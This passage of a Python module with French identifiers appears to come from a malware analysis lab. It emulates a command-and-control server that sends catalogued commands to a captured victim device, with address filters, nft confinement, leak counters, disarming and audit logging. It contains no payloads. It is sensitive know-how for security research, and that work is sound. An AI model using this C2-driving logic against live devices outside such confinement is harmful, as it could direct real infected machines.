        with os.fdopen(fd, "w") as f:
            f.write(json.dumps({"passage": ident, "commande_id": commande_id,
                                "octets_b64": base64.b64encode(octets).decode("ascii")}) + "\n")
            f.flush()
            os.fsync(f.fileno())
            os.fchmod(f.fileno(), 0o640)
        os.replace(tmp, run / FICHIER_INJECTION)
    except BaseException:
        try:
            os.unlink(tmp)
        except OSError:
            pass
        raise


def _lire_temoin(c: Chemins) -> dict | None:
    try:
        dfd = os.open(c.run, _LIRE | os.O_DIRECTORY)
    except OSError:
        return None
    try:
        brut = _lire_borne(dfd, FICHIER_ENVOYEE, 4096)
    finally:
        os.close(dfd)
    try:
        t = json.loads(brut) if brut else None
    except ValueError:
        return None
    return t if isinstance(t, dict) else None


def _arguments_emules(params) -> list[str] | str:
    """Paramètres typés de l'ensemble FERMÉ EMULE_PARAMS → arguments sur le fil (ordre fixe), ou un code de refus."""
    if not isinstance(params, dict) or any(k not in EMULE_PARAMS for k in params):
        return "emule_arguments_invalides"
    args = []
    if "cible" in params:
        if not c2.cible_autorisee(params["cible"]):
            return "emule_cible_refusee"
        args.append(params["cible"])
    if "port" in params:
        v = params["port"]
        if type(v) is not int or not 1 <= v <= 65535:
            return "emule_arguments_invalides"
        args.append(str(v))
    if "duree" in params:
        v = params["duree"]
        if type(v) is not int or not 1 <= v <= EMULE_DUREE_MAX:
            return "emule_arguments_invalides"
        args.append(str(v))
    return args


def _entier_hors_plages(jeton: str) -> bool:
    """Entier de 8 chiffres ou plus lu comme une adresse IPv4 (forme « 134744072 ») hors des plages autorisées."""
    v = int(jeton)
    if v > 0xFFFFFFFF:
        return True
    return not c2.cible_autorisee(str(ipaddress.IPv4Address(v)))


def construire_commande(entree: dict, params) -> bytes | str:
    """Octets envoyés à la victime (commande du catalogue + arguments + « \\n », ≤ grammaire.COMMANDE_MAX), ou un
    code de refus. Filtre de PREMIER rang sur le texte (commande apprise comprise) : adresse IPv4 pointée hors des
    plages autorisées, entier de 8 chiffres ou plus lu comme une IPv4 hors plages, jeton hexadécimal `0x…`, jeton
    d'allure IPv6, ou nom d'hôte (lettres, point, terminaison de type domaine) : refus. Ce filtre ne voit pas une
    cible codée autrement (octets bruts d'un protocole binaire, encodage propre à une famille) : le CONFINEMENT
    repose en dernier ressort sur nft (forward en `policy drop` depuis br-devlab, compté ; tout TCP/UDP de la victime
    DNATé vers le puits, DNS compris ; sortie de l'uid du service bornée au pont), pas sur ce filtre."""
    from .grammaire import COMMANDE_MAX
    args = _arguments_emules(params)
    if isinstance(args, str):
        return args
    texte = " ".join([entree["commande"].rstrip("\n"), *args]) + "\n"
    if (any(not c2.cible_autorisee(j) for j in _IPV4_JETON.findall(texte)) or _IPV6_JETON.search(texte)
            or _HEX_JETON.search(texte) or _NOM_HOTE.search(texte)
            or any(_entier_hors_plages(j) for j in _ENTIER_JETON.findall(texte))):
        return "emule_cible_refusee"
    octets = texte.encode("utf-8", "surrogatepass")
    if len(octets) > COMMANDE_MAX:
        return "emule_commande_trop_longue"
    return octets


def _controle_sortie(c: Chemins, ident: str, rapport: dict) -> None:
    """Compteurs nft relus : fuite, octets_sortis > 0 ou illisibles ⇒ désarmement, alerte, passage interrompu."""
    m = c2.mesurer_octets(ctl)
    s = m["octets_sortis"]
    code = None
    if m["fuite"] or (type(s) is int and s > 0):
        code = "emule_fuite"
    elif s is None:
        code = "emule_compteurs_illisibles"  # jamais affirmé sain
    if code:
        rapport.update(alarme=code, octets_sortis=s)
        _desarmer(c, ident, code)
        audit("devicelab_alerte", ident, code)
        raise ErreurDevicelab(code)


class _Emulation:
    """État de la phase émulée : au plus UNE commande posée (en attente du puits) OU en fenêtre d'observation."""

    def __init__(self, c: Chemins, ident: str, rapport: dict):
        self.c, self.ident, self.rapport = c, ident, rapport
        self.posee: dict | None = None      # entrée de rapport de la commande posée
        self.sha: str | None = None
        self.disparue_a: float | None = None
        self.fenetre_fin = 0.0               # fenêtre ouverte à la consommation

    def occupee(self) -> bool:
        return (self.posee is not None or bool(self.fenetre_fin) or _present(self.c.run / FICHIER_INJECTION)
                or _present(_aut_emule(self.c, self.ident)))

    def _clore_posee(self, statut: str) -> None:
        self.posee["statut"] = statut
        self.posee = self.sha = self.disparue_a = None
        ctl("c2-emule-retirer", self.ident, delai=15)

    def suivre(self) -> None:
        """Consommation par le puits, fin de fenêtre (compteurs relus), contrôle pendant la fenêtre."""
        if self.posee is not None:
            t = _lire_temoin(self.c)
            if t is not None and t.get("passage") == self.ident and t.get("commande_id") == \
                    self.posee["commande_id"] and t.get("sha256") == self.sha:
                try:
                    os.unlink(self.c.run / FICHIER_ENVOYEE)
                except FileNotFoundError:
                    pass
                self._clore_posee("injectee")
                self.fenetre_fin = time.monotonic() + FENETRE_EMULE  # la fenêtre part de la consommation
            elif not _present(self.c.run / FICHIER_INJECTION):
                self.disparue_a = self.disparue_a or time.monotonic()
                if time.monotonic() - self.disparue_a >= GRACE_TEMOIN:
                    self._clore_posee("refusee_puits")
        if self.fenetre_fin:
            _controle_sortie(self.c, self.ident, self.rapport)  # pendant, et à la fin de la fenêtre
            if time.monotonic() >= self.fenetre_fin:
                self.fenetre_fin = 0.0

    def poser(self, vu: dict, cid: str, octets: bytes) -> str | None:
        sha = hashlib.sha256(octets).hexdigest()
        if ctl("c2-emuler", self.ident, cid, sha, delai=15).returncode != 0:  # audit + autorisation root d'abord
            return "emule_audit"
        _ecrire_injection(self.c.run, self.ident, cid, octets)
        vu["statut"] = "posee"
        self.posee, self.sha = vu, sha
        return None

    def terminer(self) -> None:
        if self.posee is not None:
            _retirer_injection(self.c)
            self._clore_posee("non_livree")


def _phase_emulee(c: Chemins, ident: str, clone: Clone, veille: "_Veilleur", emule: dict, rapport: dict) -> None:
    gestes, entrees = emule["gestes"], emule["entrees"]
    em = _Emulation(c, ident, rapport)
    fini = False
    try:
        while not fini and clone.restant() > 0:
            veille.verifier()
            em.suivre()
            g = gestes(min(VEILLE_PAS * 5, max(0.0, clone.restant())))
            if g == FIN_GESTES:
                fini = True
                continue
            if g is None:
                continue
            cid, params = g if isinstance(g, tuple) and len(g) == 2 else (None, None)
            vu = {"commande_id": cid if isinstance(cid, str) and _ID_COMMANDE.fullmatch(cid) else None,
                  "effet": None, "statut": None, "arguments": None,
                  "t": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())}
            rapport["emulations"].append(vu)
            code = None
            e = entrees.get(cid) if vu["commande_id"] else None
            if em.occupee():
                code = "emule_commande_en_cours"
            elif e is None:
                code = "emule_commande_inconnue"
            elif e.get("etat") != "observee":
                code = "emule_commande_non_observee"
            if e is not None:
                vu["effet"] = e.get("effet")
            octets = None
            if code is None:
                octets = construire_commande(e, params)
                if isinstance(octets, str):
                    code = octets
            if code is None:
                vu["arguments"] = {k: params[k] for k in EMULE_PARAMS if k in params}
                code = em.poser(vu, cid, octets)
            if code is not None:
                vu["statut"] = code
                audit("devicelab_refus", ident, code)
        # FIN : une fenêtre ouverte va à son terme (bornée par la vie du clone) ; une commande jamais consommée
        # est « non_livree ».
        while em.fenetre_fin and clone.restant() > 0:
            veille.verifier()
            em.suivre()
            time.sleep(VEILLE_PAS)
    finally:
        em.terminer()


def _synthese_emule(dossier: Path, rapport: dict) -> None:
    """Fin d'un passage émulé : compteurs nft (octets_tor_c2 et octets_sortis attendus 0), ordre d'attaque (segments
    d'origine emule/script). Une fuite mesurée ici, non vue pendant la phase, est aussi auditée en alerte."""
    m = c2.mesurer_octets(ctl)
    rapport.update(octets_sortis=m["octets_sortis"], octets_sortis_source="nft" if m["octets_sortis"] is not None
                   else "non_mesure", octets_tor_c2=m["octets_tor_c2"], fuite=m["fuite"])
    echanges = _echanges(dossier)
    rapport["c2_echanges"] = len(echanges)
    st = dossier / "strace-hote.txt"
    texte = st.read_text("utf-8", "replace") if st.is_file() else None
    rapport["trace_tronquee"] = c2.trace_tronquee(texte)
    rapport["ordre_attaque"] = c2.ordre_attaque(echanges, texte, _flux(dossier), tronquee=rapport["trace_tronquee"])
    tor = m["octets_tor_c2"]
    if (m["fuite"] or (type(tor) is int and tor > 0)) and rapport.get("alarme") != "emule_fuite":
        rapport["alarme"] = "emule_fuite"
        audit("devicelab_alerte", rapport["id"], "emule_fuite")


def passer_emule(modele_nom: str, session: Path, ident: str, catalogue: Path, gestes,
                 duree: int | None = None, chemins: Chemins | None = None, repertoire_modeles: Path | None = None,
                 scenario_nom: str | None = None) -> Path:
    """C2 émulé (#4650, mode 3). `catalogue` : grammaire de la famille de la victime (au moins une entrée
    `observee`, sinon refus `emule_sans_observee`). `gestes(delai)` : guichet des gestes d'administrateur, rend
    `(commande_id, {cible?, port?, duree?})`, None (rien pendant `delai`) ou FIN_GESTES. Même structure de sûreté
    que le rejeu (verrou, purge, preuve d'isolement, `c2-desarmer` et requête retirée dans le `finally`)."""
    from . import grammaire
    try:
        entrees, _ = grammaire.charger_diagnostic(Path(catalogue))
    except (grammaire.GrammaireRefuse, OSError, ValueError):
        audit("devicelab_refus", ident if isinstance(ident, str) and MOTIF_ID.fullmatch(ident) else "-",
              "emule_grammaire_illisible")
        raise ErreurDevicelab("emule_grammaire_illisible") from None
    etat = grammaire.etat_courant(entrees)
    if not any(e.get("etat") == "observee" for e in etat.values()):
        audit("devicelab_refus", ident if isinstance(ident, str) and MOTIF_ID.fullmatch(ident) else "-",
              "emule_sans_observee")
        raise ErreurDevicelab("emule_sans_observee")
    if not callable(gestes):
        raise ErreurDevicelab("emule_gestes_invalides")
    return _passer_rejeu(modele_nom, session, ident, duree, chemins, repertoire_modeles, scenario_nom,
                         emule={"gestes": gestes, "entrees": etat})
